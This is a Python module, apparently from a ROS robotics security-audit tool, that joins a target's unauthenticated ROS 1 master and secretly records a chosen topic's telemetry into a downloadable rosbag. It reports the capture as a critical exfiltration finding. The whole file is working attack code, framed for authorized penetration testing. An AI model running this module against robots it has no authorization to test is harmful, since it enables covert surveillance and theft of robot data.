"""
ros1_bag_steal: records a ROS 1 topic to a rosbag (.bag) file for
duration_seconds and makes it available for download via /api/v1/audits/{id}/bag.

ROS 1 equivalent of ros2_bag_steal. Simpler implementation because
rosbag.Bag is in the `rosbag` package from Noetic (always installed).

Flujo:
  1. Resolve master_uri and register node "rosario_bag_thief" with the master.
  2. Resolve the message class with rostopic.get_topic_class(blocking=True).
  3. Subscriber with a callback that calls bag.write(topic, msg).
  4. After duration_seconds, close the bag and return its path.

The file is stored at {BAGS_DIR}/{session_id}.bag — the /audits/{id}/bag endpoint
the backend serves it. Unlike ROS 2 (which writes a directory), here
it is a single file, so there is no need to package it as tar.
"""
from __future__ import annotations

import json
import os
import time
from pathlib import Path

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams, install_graceful_sigterm

BAGS_DIR = Path(os.environ.get("BAGS_DIR", "/data/bags"))


class ROS1BagStealModule(AttackModule):
    MODULE_NAME = "ros1_bag_steal"
    ROS_VERSION = "1"
    PHASE = "post"
    DEFAULT_DURATION = 60
    DESCRIPTION = (
        "Records a ROS 1 topic to a rosbag (.bag) file for "
        "duration_seconds. The file is available for download — "
        "demonstrates passive telemetry exfiltration without authentication."
    )
    REQUIRED_PARAMS = ["topic"]
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic' (e.g. /chatter)")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        import rosbag
        import rostopic

        master_uri = params.master_uri or f"http://{params.target_ip}:11311"
        os.environ["ROS_MASTER_URI"] = master_uri

        BAGS_DIR.mkdir(parents=True, exist_ok=True)
        bag_path = BAGS_DIR / f"{params.audit_session_id}.bag"
        if bag_path.exists():
            bag_path.unlink()

        self.log.info(
            f"Starting bag_steal — topic={params.topic} duration={params.duration_seconds}s "
            f"master={master_uri} → {bag_path}"
        )

        # Resolve the message class. If the master has no publisher for the topic yet,
        # this topic, get_topic_class waits (blocking=True) until it finds it
        # or until the master returns the type.
        try:
            msg_class, real_topic, _ = rostopic.get_topic_class(params.topic, blocking=True)
        except Exception as e:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.INFO,
                summary=f"Could not resolve the type of '{params.topic}': {e}",
                findings=[], success=False, error_message=str(e),
            )
        if msg_class is None:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.LOW,
                summary=f"Topic '{params.topic}' not advertised by the master",
                findings=[Finding(
                    title=f"No publishers for '{params.topic}'",
                    description="rostopic.get_topic_class returned None — no publishers found.",
                    evidence=f"master_uri={master_uri}", severity=Severity.LOW,
                )],
                success=True,
            )

        bag = rosbag.Bag(str(bag_path), "w")
        counters = {"n": 0, "bytes": 0}

        def _cb(msg):
            try:
                bag.write(params.topic, msg)
                counters["n"] += 1
                # Approximate size: serialize to a no-op buffer
                try:
                    from io import BytesIO
                    buf = BytesIO()
                    msg.serialize(buf)
                    counters["bytes"] += buf.tell()
                except Exception:
                    pass
                if counters["n"] % 50 == 1:
                    self.log.info(f"Recorded {counters['n']} messages ({counters['bytes']} bytes aprox)")
            except Exception as e:
                self.log.warning(f"bag.write failed: {e}")

        rospy.init_node("rosario_bag_thief", anonymous=True, disable_signals=True)
        install_graceful_sigterm("bag capture cancelled")
        sub = rospy.Subscriber(real_topic or params.topic, msg_class, _cb, queue_size=200)
        try:
            start = time.time()
            deadline = start + params.duration_seconds
            # Progress every ~5% (throttled by elapsed/total). Without throttling, a
            # while a 10 Hz loop would flood Redis with 100 publishes/s.
            last_pct = -5
            while time.time() < deadline and not rospy.is_shutdown():
                rospy.rostime.wallsleep(0.1)
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(params.duration_seconds, 1))
                if pct - last_pct >= 5:
                    self.log.progress(elapsed / params.duration_seconds, f"grabando · {counters['n']} msgs")
                    last_pct = pct
            self.log.progress(1.0, "finished")
        finally:
            try: sub.unregister()
            except Exception: pass
            try: bag.close()
            except Exception: pass

        size = bag_path.stat().st_size if bag_path.exists() else 0

        if counters["n"] == 0:
            return AuditReportSchema(
                session_id=params.audit_session_id, module_name=self.MODULE_NAME,
                severity=Severity.LOW,
                summary=f"No messages on '{params.topic}' for {params.duration_seconds}s",
                findings=[Finding(
                    title=f"Topic '{params.topic}' inactive",
                    description="Subscription established, but no publisher sent data during the window.",
                    evidence=f"topic={params.topic}, duration={params.duration_seconds}s",
                    severity=Severity.LOW,
                )],
                raw_output=json.dumps({"messages": 0, "bag": str(bag_path), "size_bytes": size}, indent=2),
                success=True,
            )

        findings = [Finding(
            title=f"Complete exfiltration of '{params.topic}' to rosbag ({counters['n']} msgs)",
            description=(
                f"Recorded {counters['n']} messages (~{counters['bytes']} serialized bytes) "
                f"from topic '{params.topic}' to a rosbag file. TCPROS does not "
                f"require authentication: any node registered with the master can "
                f"subscribe and archive all telemetry without the system detecting it."
            ),
            evidence=f"bag={bag_path.name} ({size} bytes), msg_class={msg_class.__name__}",
            severity=Severity.CRITICAL,
        )]

        return AuditReportSchema(
            session_id=params.audit_session_id, module_name=self.MODULE_NAME,
            severity=Severity.CRITICAL,
            summary=(
                f"Exfiltrated {counters['n']} messages from '{params.topic}' "
                f"a rosbag ({size} bytes) — descargable."
            ),
            findings=findings,
            raw_output=json.dumps({
                "messages": counters["n"],
                "bytes_approx": counters["bytes"],
                "bag_path": str(bag_path),
                "size_bytes": size,
                "topic": params.topic,
                "msg_class": msg_class.__name__,
            }, indent=2),
            success=True,
        )
